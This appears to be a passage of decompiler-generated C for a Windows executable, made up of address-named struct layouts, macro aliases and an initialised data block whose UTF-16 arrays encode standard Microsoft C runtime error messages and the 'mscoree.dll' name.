#define byte_40f034 data_40ed1c.byte_40f034
#define byte_40f03c data_40ed1c.byte_40f03c
#define byte_40f044 data_40ed1c.byte_40f044
#define byte_40f058 data_40ed1c.byte_40f058
#define byte_40f068 data_40ed1c.byte_40f068
#define byte_40f07c data_40ed1c.byte_40f07c
#define byte_40f090 data_40ed1c.byte_40f090
#define byte_40f0a0 data_40ed1c.byte_40f0a0
#define byte_40f0b0 data_40ed1c.byte_40f0b0
#define byte_40f0c0 data_40ed1c.byte_40f0c0
#define byte_40f0c8 data_40ed1c.byte_40f0c8
#define byte_40f0d0 data_40ed1c.byte_40f0d0
#define byte_40f0d8 data_40ed1c.byte_40f0d8
#define byte_40f0e0 data_40ed1c.byte_40f0e0
#define byte_40f0e8 data_40ed1c.byte_40f0e8
#define byte_40f0f0 data_40ed1c.byte_40f0f0
struct data_40f388 { // next to each other, as in the program
  unsigned __int8 byte_40f388[1160]; // its end is not proven
  unsigned __int8 byte_40f810[384]; // its end is not proven
  unsigned __int8 byte_40f990[256]; // its end is not proven
  unsigned __int8 byte_40fa90[16]; // its end is not proven
};
extern struct data_40f388 data_40f388;
#define byte_40f388 data_40f388.byte_40f388
#define byte_40f810 data_40f388.byte_40f810
#define byte_40f990 data_40f388.byte_40f990
#define byte_40fa90 data_40f388.byte_40fa90
struct data_4103bc { // next to each other, as in the program
  unsigned __int8 byte_4103bc[12]; // its end is not proven
  void *more_4103c8[2];
  unsigned __int8 byte_4103d0[12]; // its end is not proven
  void *more_4103dc[1];
  void *off_4103e0[1]; // its end is not proven
  unsigned __int8 more_4103e4[4];
  void *more_4103e8[1];
  unsigned __int8 more_4103ec[20];
  void *more_410400[1];
  unsigned __int8 more_410404[12];
};
extern struct data_4103bc data_4103bc;
#define byte_4103bc data_4103bc.byte_4103bc
#define byte_4103d0 data_4103bc.byte_4103d0
#define off_4103e0 data_4103bc.off_4103e0
struct data_410420 { // next to each other, as in the program
  unsigned __int8 byte_410420[40];
  void *more_410448[1];
  unsigned __int8 more_41044c[28];
  void *more_410468[1];
  unsigned __int8 more_41046c[28];
  void *more_410488[1];
  unsigned __int8 more_41048c[28];
  void *more_4104a8[1];
  unsigned __int8 byte_4104ac[4]; // its end is not proven
  void *more_4104b0[1];
  unsigned __int8 more_4104b4[4];
  void *more_4104b8[1];
  unsigned __int8 more_4104bc[4];
  void *more_4104c0[2];
  unsigned __int8 more_4104c8[4];
  void *more_4104cc[1];
  unsigned __int8 more_4104d0[16];
  void *more_4104e0[1];
  unsigned __int8 more_4104e4[4];
  void *more_4104e8[1];
  unsigned __int8 more_4104ec[16];
  void *more_4104fc[1];
  unsigned __int8 more_410500[20];
  void *more_410514[2];
  unsigned __int8 more_41051c[28];
  void *more_410538[1];
  unsigned __int8 more_41053c[28];
  void *more_410558[1];
  unsigned __int8 more_41055c[28];
  void *more_410578[1];
  unsigned __int8 more_41057c[28];
  void *more_410598[1];
  unsigned __int8 more_41059c[28];
  void *more_4105b8[1];
  unsigned __int8 more_4105bc[8];
  void *more_4105c4[1];
  unsigned __int8 more_4105c8[24];
  void *more_4105e0[1];
  unsigned __int8 more_4105e4[28];
  void *more_410600[1];
  unsigned __int8 more_410604[28];
  void *more_410620[1];
  unsigned __int8 more_410624[28];
  void *more_410640[1];
  unsigned __int8 more_410644[28];
  void *more_410660[1];
  unsigned __int8 more_410664[28];
  void *more_410680[1];
  unsigned __int8 more_410684[8];
  void *more_41068c[1];
  unsigned __int8 more_410690[24];
  void *more_4106a8[1];
  unsigned __int8 more_4106ac[8];
  void *more_4106b4[1];
  unsigned __int8 more_4106b8[24];
  void *more_4106d0[1];
  unsigned __int8 more_4106d4[24];
  void *more_4106ec[2];
  unsigned __int8 more_4106f4[28];
  void *more_410710[1];
  unsigned __int8 more_410714[24];
  void *more_41072c[2];
  unsigned __int8 more_410734[28];
  void *more_410750[1];
  unsigned __int8 more_410754[28];
  void *more_410770[1];
  unsigned __int8 more_410774[28];
  void *more_410790[1];
  unsigned __int8 more_410794[28];
  void *more_4107b0[1];
  unsigned __int8 more_4107b4[28];
  void *more_4107d0[1];
  unsigned __int8 more_4107d4[28];
  void *more_4107f0[1];
  unsigned __int8 more_4107f4[28];
  void *more_410810[1];
  unsigned __int8 more_410814[28];
  void *more_410830[1];
  unsigned __int8 more_410834[8];
  void *more_41083c[1];
  unsigned __int8 more_410840[24];
  void *more_410858[1];
  unsigned __int8 more_41085c[28];
  void *more_410878[1];
  unsigned __int8 more_41087c[24];
  void *more_410894[2];
  unsigned __int8 more_41089c[2404];
};
extern struct data_410420 data_410420;
#define byte_410420 data_410420.byte_410420
#define byte_4104ac data_410420.byte_4104ac
struct data_412000 { // next to each other, as in the program
  void *off_412000[1];
  unsigned __int8 more_412004[24];
  void *off_41201c[1];
  unsigned __int8 more_412020[24];
  int dword_412038;
  int dword_41203c;
  int dword_412040;
  unsigned __int8 unnamed_412044[4];
  int dword_412048[89];
  unsigned __int8 unnamed_4121ac[4];
  unsigned __int8 byte_4121b0[4];
  unsigned __int8 byte_4121b4[12]; // its end is not proven
  void *more_4121c0[4];
  void *off_4121d0[1]; // its end is not proven
  unsigned __int8 more_4121d4[4];
  void *more_4121d8[1];
  unsigned __int8 more_4121dc[596];
};
extern struct data_412000 data_412000;
#define off_412000 data_412000.off_412000
#define off_41201c data_412000.off_41201c
#define dword_412038 data_412000.dword_412038
#define dword_41203c data_412000.dword_41203c
#define dword_412040 data_412000.dword_412040
#define dword_412048 data_412000.dword_412048
#define byte_4121b0 data_412000.byte_4121b0
#define byte_4121b4 data_412000.byte_4121b4
#define off_4121d0 data_412000.off_4121d0
#define unk_41204c (*(int (*)[89])((char *)&data_412000 + 76))
#define unk_412430 (*(_BYTE *)((char *)&data_412000 + 1072))
struct data_412478 { // next to each other, as in the program
  int dword_412478[1];
  int dword_41247c[1]; // its end is not proven
  int dword_412480[2];
  unsigned __int8 byte_412488[64];
  unsigned __int8 byte_4124c8[64];
  void *off_412508[2]; // its end is not proven
  void *off_412510[1];
  unsigned __int8 more_412514[20];
  unsigned __int8 byte_412528[64];
  int dword_412568;
  int dword_41256c;
  int dword_412570[71];
  unsigned __int8 unnamed_41268c[4];
  void *off_412690[10];
  unsigned __int8 unnamed_4126b8[16];
  unsigned __int8 byte_4126c8[1064]; // its end is not proven
  int dword_412af0;
  unsigned __int8 byte_412af4[4];
  unsigned __int8 byte_412af8[243];
  unsigned __int8 unnamed_412beb[1];
  unsigned __int8 byte_412bec[4]; // its end is not proven
  void *off_412bf0[43];
  unsigned __int8 more_412c9c[12];
  void *more_412ca8[43];
  unsigned __int8 more_412d54[4];
  unsigned __int8 byte_412d58[88]; // its end is not proven
  void *more_412db0[1];
  unsigned __int8 more_412db4[12];
  void *more_412dc0[1];
  unsigned __int8 more_412dc4[12];
  void *more_412dd0[1];
  unsigned __int8 more_412dd4[12];
  void *more_412de0[1];
  unsigned __int8 more_412de4[12];
  void *more_412df0[1];
  unsigned __int8 more_412df4[32];
  void *more_412e14[1];
  unsigned __int8 more_412e18[8];
  void *more_412e20[4];
  int dword_412e30;
  void *off_412e34[2];
  unsigned __int8 more_412e3c[8];
  int dword_412e44;
  int dword_412e48;
  int dword_412e4c[1]; // its end is not proven
  int dword_412e50[12]; // its end is not proven
  int dword_412e80[1];
  int dword_412e84[19]; // its end is not proven
  unsigned __int8 byte_412ed0[4];
  unsigned __int8 byte_412ed4[4];
  int dword_412ed8;
  int dword_412edc;
  int dword_412ee0;
  int dword_412ee4;
  int dword_412ee8;
  int dword_412eec;
  int dword_412ef0;
  int dword_412ef4;
  int dword_412ef8;
  int dword_412efc;
  unsigned __int8 unnamed_412f00[8];
  int dword_412f08;
  int dword_412f0c;
  int dword_412f10;
  int dword_412f14;
  int dword_412f18;
  int dword_412f1c;
  int dword_412f20;
  int dword_412f24;
};
extern struct data_412478 data_412478;
#define dword_412478 data_412478.dword_412478
#define dword_41247c data_412478.dword_41247c
#define dword_412480 data_412478.dword_412480
#define byte_412488 data_412478.byte_412488
#define byte_4124c8 data_412478.byte_4124c8
#define off_412508 data_412478.off_412508
#define off_412510 data_412478.off_412510
#define byte_412528 data_412478.byte_412528
#define dword_412568 data_412478.dword_412568
#define dword_41256c data_412478.dword_41256c
#define dword_412570 data_412478.dword_412570
#define off_412690 data_412478.off_412690
#define byte_4126c8 data_412478.byte_4126c8
#define dword_412af0 data_412478.dword_412af0
#define byte_412af4 data_412478.byte_412af4
#define byte_412af8 data_412478.byte_412af8
#define byte_412bec data_412478.byte_412bec
#define off_412bf0 data_412478.off_412bf0
#define byte_412d58 data_412478.byte_412d58
#define dword_412e30 data_412478.dword_412e30
#define off_412e34 data_412478.off_412e34
#define dword_412e44 data_412478.dword_412e44
#define dword_412e48 data_412478.dword_412e48
#define dword_412e4c data_412478.dword_412e4c
#define dword_412e50 data_412478.dword_412e50
#define dword_412e80 data_412478.dword_412e80
#define dword_412e84 data_412478.dword_412e84
#define byte_412ed0 data_412478.byte_412ed0
#define byte_412ed4 data_412478.byte_412ed4
#define dword_412ed8 data_412478.dword_412ed8
#define dword_412edc data_412478.dword_412edc
#define dword_412ee0 data_412478.dword_412ee0
#define dword_412ee4 data_412478.dword_412ee4
#define dword_412ee8 data_412478.dword_412ee8
#define dword_412eec data_412478.dword_412eec
#define dword_412ef0 data_412478.dword_412ef0
#define dword_412ef4 data_412478.dword_412ef4
#define dword_412ef8 data_412478.dword_412ef8
#define dword_412efc data_412478.dword_412efc
#define dword_412f08 data_412478.dword_412f08
#define dword_412f0c data_412478.dword_412f0c
#define dword_412f10 data_412478.dword_412f10
#define dword_412f14 data_412478.dword_412f14
#define dword_412f18 data_412478.dword_412f18
#define dword_412f1c data_412478.dword_412f1c
#define dword_412f20 data_412478.dword_412f20
#define dword_412f24 data_412478.dword_412f24
#define unk_412574 (*(int (*)[71])((char *)&data_412478 + 252))
#define unk_412afc (*(_BYTE *)((char *)&data_412478 + 1668))
#define unk_412b08 (*(_BYTE *)((char *)&data_412478 + 1680))
#define unk_412be8 (*(int *)((char *)&data_412478 + 1904))
struct data_41308c { // next to each other, as in the program
  unsigned __int8 byte_41308c[8];
  unsigned __int8 byte_413094[16];
  int dword_4130a4;
  int dword_4130a8;
  unsigned __int8 unnamed_4130ac[48];
  unsigned __int8 byte_4130dc[27];
  unsigned __int8 unnamed_4130f7[1];
  unsigned __int8 byte_4130f8[28];
  unsigned __int8 unnamed_413114[8];
  unsigned __int8 byte_41311c[26];
  unsigned __int8 unnamed_413136[2];
  unsigned __int8 byte_413138[17];
  unsigned __int8 unnamed_413149[11];
  unsigned __int8 byte_413154[4];
  unsigned __int8 byte_413158[32];
  int dword_413178;
  int dword_41317c;
  unsigned __int8 byte_413180[9];
  unsigned __int8 unnamed_413189[3];
  unsigned __int8 byte_41318c[4];
};
#define byte_41308c data_41308c.byte_41308c
#define byte_413094 data_41308c.byte_413094
#define dword_4130a4 data_41308c.dword_4130a4
#define dword_4130a8 data_41308c.dword_4130a8
#define byte_4130dc data_41308c.byte_4130dc
#define byte_4130f8 data_41308c.byte_4130f8
#define byte_41311c data_41308c.byte_41311c
#define byte_413138 data_41308c.byte_413138
#define byte_413154 data_41308c.byte_413154
#define byte_413158 data_41308c.byte_413158
#define dword_413178 data_41308c.dword_413178
#define dword_41317c data_41308c.dword_41317c
#define byte_413180 data_41308c.byte_413180
#define byte_41318c data_41308c.byte_41318c
struct data_519464 { // next to each other, as in the program
  int dword_519464[3]; // its end is not proven
  int dword_519470;
  int dword_519474;
  unsigned __int8 unnamed_519478[4];
  int dword_51947c;
  int dword_519480;
  int dword_519484;
  unsigned __int8 unnamed_519488[4];
  int dword_51948c;
};
extern struct data_519464 data_519464;
#define dword_519464 data_519464.dword_519464
#define dword_519470 data_519464.dword_519470
#define dword_519474 data_519464.dword_519474
#define dword_51947c data_519464.dword_51947c
#define dword_519480 data_519464.dword_519480
#define dword_519484 data_519464.dword_519484
#define dword_51948c data_519464.dword_51948c
extern int dword_5194d8;
struct data_519794 { // next to each other, as in the program
  unsigned __int8 byte_519794[16];
  int dword_5197a4;
  int dword_5197a8;
  int dword_5197ac;
  unsigned __int8 unnamed_5197b0[4];
  int dword_5197b4;
  int dword_5197b8;
  int dword_5197bc;
  unsigned __int8 unnamed_5197c0[4];
  int dword_5197c4;
  unsigned __int8 unnamed_5197c8[16];
  unsigned __int8 byte_5197d8[50];
  unsigned __int8 byte_51980a[520];
  unsigned __int16 word_519a12;
  unsigned __int8 unnamed_519a14[1004];
  int dword_519e00;
  int dword_519e04;
  int dword_519e08;
  int dword_519e0c;
  int dword_519e10;
};
#define byte_519794 data_519794.byte_519794
#define dword_5197a4 data_519794.dword_5197a4
#define dword_5197a8 data_519794.dword_5197a8
#define dword_5197ac data_519794.dword_5197ac
#define dword_5197b4 data_519794.dword_5197b4
#define dword_5197b8 data_519794.dword_5197b8
#define dword_5197bc data_519794.dword_5197bc
#define dword_5197c4 data_519794.dword_5197c4
#define byte_5197d8 data_519794.byte_5197d8
#define byte_51980a data_519794.byte_51980a
#define word_519a12 data_519794.word_519a12
#define dword_519e00 data_519794.dword_519e00
#define dword_519e04 data_519794.dword_519e04
#define dword_519e08 data_519794.dword_519e08
#define dword_519e0c data_519794.dword_519e0c
#define dword_519e10 data_519794.dword_519e10
struct data_519ed8 { // next to each other, as in the program
  unsigned __int8 byte_519ed8[260];
  unsigned __int8 byte_519fdc;
  unsigned __int8 unnamed_519fdd[3];
  int dword_519fe0;
  int dword_519fe4;
  int dword_519fe8;
  int dword_519fec;
  unsigned __int8 byte_519ff0[336]; // its end is not proven
  int dword_51a140;
  int dword_51a144;
  int dword_51a148;
  int dword_51a14c;
  int dword_51a150;
  unsigned __int8 unnamed_51a154[4];
  int dword_51a158;
  int dword_51a15c;
};
#define byte_519ed8 data_519ed8.byte_519ed8
#define byte_519fdc data_519ed8.byte_519fdc
#define dword_519fe0 data_519ed8.dword_519fe0
#define dword_519fe4 data_519ed8.dword_519fe4
#define dword_519fe8 data_519ed8.dword_519fe8
#define dword_519fec data_519ed8.dword_519fec
#define byte_519ff0 data_519ed8.byte_519ff0
#define dword_51a140 data_519ed8.dword_51a140
#define dword_51a144 data_519ed8.dword_51a144
#define dword_51a148 data_519ed8.dword_51a148
#define dword_51a14c data_519ed8.dword_51a14c
#define dword_51a150 data_519ed8.dword_51a150
#define dword_51a158 data_519ed8.dword_51a158
#define dword_51a15c data_519ed8.dword_51a15c
struct data_51a1a0 { // next to each other, as in the program
  unsigned __int8 byte_51a1a0[4];
  unsigned __int8 byte_51a1a4[64];
  int dword_51a1e4;
  int dword_51a1e8;
  int dword_51a1ec;
  int dword_51a1f0;
  int dword_51a1f4;
  unsigned __int8 unnamed_51a1f8[8];
  int dword_51a200[64];
  unsigned __int8 unnamed_51a300[4];
  int dword_51a304;
  unsigned __int8 unnamed_51a308[24];
  unsigned __int8 byte_51a320[4096]; // its end is not proven
  int dword_51b320;
  int dword_51b324;
  int dword_51b328;
  int dword_51b32c;
  int dword_51b330;
  unsigned __int8 unnamed_51b334[8];
  int dword_51b33c;
};
extern struct data_51a1a0 data_51a1a0;
#define byte_51a1a0 data_51a1a0.byte_51a1a0
#define byte_51a1a4 data_51a1a0.byte_51a1a4
#define dword_51a1e4 data_51a1a0.dword_51a1e4
#define dword_51a1e8 data_51a1a0.dword_51a1e8
#define dword_51a1ec data_51a1a0.dword_51a1ec
#define dword_51a1f0 data_51a1a0.dword_51a1f0
#define dword_51a1f4 data_51a1a0.dword_51a1f4
#define dword_51a200 data_51a1a0.dword_51a200
#define dword_51a304 data_51a1a0.dword_51a304
#define byte_51a320 data_51a1a0.byte_51a320
#define dword_51b320 data_51a1a0.dword_51b320
#define dword_51b324 data_51a1a0.dword_51b324
#define dword_51b328 data_51a1a0.dword_51b328
#define dword_51b32c data_51a1a0.dword_51b32c
#define dword_51b330 data_51a1a0.dword_51b330
#define dword_51b33c data_51a1a0.dword_51b33c
#define unk_51a204 (*(_BYTE *)((char *)&data_51a1a0 + 100))
int dword_40e0b8 = 69086;
int dword_40e0bc = 69100;
int dword_40e0c0 = 69114;
struct data_40e1d4 data_40e1d4 = {
  {(void *)sub_4026ac, (void *)sub_406c85},
  "bad allocation",
  {(void *)&dword_519480, (void *)&dword_5194d8},
  "CorExitProcess",
  {109, 0, 115, 0, 99, 0, 111, 0, 114, 0, 101, 0, 101, 0, 46, 0, 100, 0, 108, 0, 108},
  {114, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 32},
  {13, 0, 10},
  {84, 0, 76, 0, 79, 0, 83, 0, 83, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {83, 0, 73, 0, 78, 0, 71, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {68, 0, 79, 0, 77, 0, 65, 0, 73, 0, 78, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 51, 0, 13, 0, 10, 0, 45},
  {"__pascal"},
  {116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 32, 0, 117, 0, 115, 0, 101, 0, 32, 0, 77, 0, 83, 0, 73, 0, 76, 0, 32, 
  0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 0, 32, 0, 116, 0, 104, 0, 105, 0, 115, 0, 32, 0, 97, 0, 115, 0, 115, 0, 
  101, 0, 109, 0, 98, 0, 108, 0, 121, 0, 32, 0, 100, 0, 117, 0, 114, 0, 105, 0, 110, 0, 103, 0, 32, 0, 110, 0, 97, 0, 116, 0, 105, 0, 118, 0, 
  101, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 
  105, 0, 111, 0, 110, 0, 10, 0, 84, 0, 104, 0, 105, 0, 115, 0, 32, 0, 105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 
  32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 0, 32, 0, 105, 0, 110, 0, 32, 0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 
  0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 46, 0, 32, 0, 73, 0, 116, 0, 32, 0, 105, 0, 115, 0, 32, 0, 109, 0, 111, 0, 115, 0, 
  116, 0, 32, 0, 108, 0, 105, 0, 107, 0, 101, 0, 108, 0, 121, 0, 32, 0, 116, 0, 104, 0, 101, 0, 32, 0, 114, 0, 101, 0, 115, 0, 117, 0, 108, 0, 
  116, 0, 32, 0, 111, 0, 102, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 105, 0, 110, 0, 103, 0, 32, 0, 97, 0, 110, 0, 32, 0, 77, 0, 83, 0, 73, 0, 
  76, 0, 45, 0, 99, 0, 111, 0, 109, 0, 112, 0, 105, 0, 108, 0, 101, 0, 100, 0, 32, 0, 40, 0, 47, 0, 99, 0, 108, 0, 114, 0, 41, 0, 32, 0, 102, 
  0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 0, 32, 0, 97, 0, 32, 0, 110, 0, 97, 0, 116, 0, 
  105, 0, 118, 0, 101, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 116, 0, 114, 0, 117, 0, 99, 0, 116, 0, 111, 0, 114, 0, 32, 0, 111, 0, 114, 0, 
  32, 0, 102, 0, 114, 0, 111, 0, 109, 0, 32, 0, 68, 0, 108, 0, 108, 0, 77, 0, 97, 0, 105, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 99, 0, 97, 0, 108, 0, 101, 0, 32, 0, 105, 
  0, 110, 0, 102, 0, 111, 0, 114, 0, 109, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 49, 0, 13, 0, 10, 0, 45},
  {"__pascal"},
  {116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 32, 0, 105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 
  122, 0, 101, 0, 32, 0, 116, 0, 104, 0, 101, 0, 32, 0, 67, 0, 82, 0, 84, 0, 32, 0, 109, 0, 111, 0, 114, 0, 101, 0, 32, 0, 116, 0, 104, 0, 97, 
  0, 110, 0, 32, 0, 111, 0, 110, 0, 99, 0, 101, 0, 46, 0, 10, 0, 84, 0, 104, 0, 105, 0, 115, 0, 32, 0, 105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 
  97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 0, 32, 0, 105, 0, 110, 0, 32, 0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 
  0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 67, 0, 82, 0, 84, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 119, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 115, 0, 116, 0, 100, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 53, 0, 13, 0, 10, 0, 45, 0, 32, 0, 112, 0, 117, 0, 114, 0, 101, 0, 32, 0, 118, 0, 105, 0, 114, 0, 116, 0, 117, 0, 
  97, 0, 108, 0, 32, 0, 102, 0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 52, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 95, 0, 111, 0, 110, 0, 101, 0, 120, 0, 105, 0, 116, 0, 47, 
  0, 97, 0, 116, 0, 101, 0, 120, 0, 105, 0, 116, 0, 32, 0, 116, 0, 97, 0, 98, 0, 108, 0, 101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  111, 0, 112, 0, 101, 0, 110, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 111, 0, 108, 0, 101, 0, 32, 0, 100, 0, 101, 0, 118, 0, 105, 0, 99, 0, 
  101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 109, 0, 117, 0, 108, 0, 116, 0, 105, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 108, 0, 111, 0, 99, 0, 107, 0, 32, 0, 
  101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 100, 
  0, 97, 0, 116, 0, 97, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 97, 0, 98, 0, 111, 0, 114, 0, 116, 0, 40, 0, 41, 0, 32, 0, 104, 0, 97, 0, 115, 
  0, 32, 0, 98, 0, 101, 0, 101, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 101, 0, 110, 0, 118, 0, 105, 0, 114, 0, 111, 0, 110, 0, 
  109, 0, 101, 0, 110, 0, 116, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 97, 0, 114, 0, 103, 0, 117, 0, 109, 0, 101, 0, 110, 0, 
  116, 0, 115, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 102, 0, 108, 0, 111, 0, 97, 0, 116, 0, 105, 0, 110, 0, 103, 0, 32, 0, 112, 0, 
  111, 0, 105, 0, 110, 0, 116, 0, 32, 0, 115, 0, 117, 0, 112, 0, 112, 0, 111, 0, 114, 0, 116, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 108, 0, 
  111, 0, 97, 0, 100, 0, 101, 0, 100, 0, 13, 0, 10},
  {2, (int)(void *)&byte_40ea40, 8, (int)(void *)&byte_40e9e8, 9, (int)(void *)&byte_40e990, 10, (int)(void *)&byte_40e948, 16, 
  (int)(void *)&byte_40e8f0, 17, (int)(void *)&byte_40e890, 18, (int)(void *)&byte_40e848, 19, (int)(void *)&byte_40e7f0, 24, 
  (int)(void *)&byte_40e780, 25, (int)(void *)&byte_40e730, 26, (int)(void *)&byte_40e6c0, 27, (int)(void *)&byte_40e650, 28, 
  (int)(void *)&byte_40e600, 30, (int)(void *)&byte_40e5c0, 31, (int)(void *)&byte_40e4f8, 32, (int)(void *)&byte_40e490, 33, 
  (int)(void *)&byte_40e2a0, 120, (int)(void *)&byte_40e27c, 121, (int)(void *)&byte_40e260, 122, (int)(void *)&byte_40e244, 252, 
  (int)(void *)&byte_40e23c, 255},
  {(void *)&byte_40e21c},
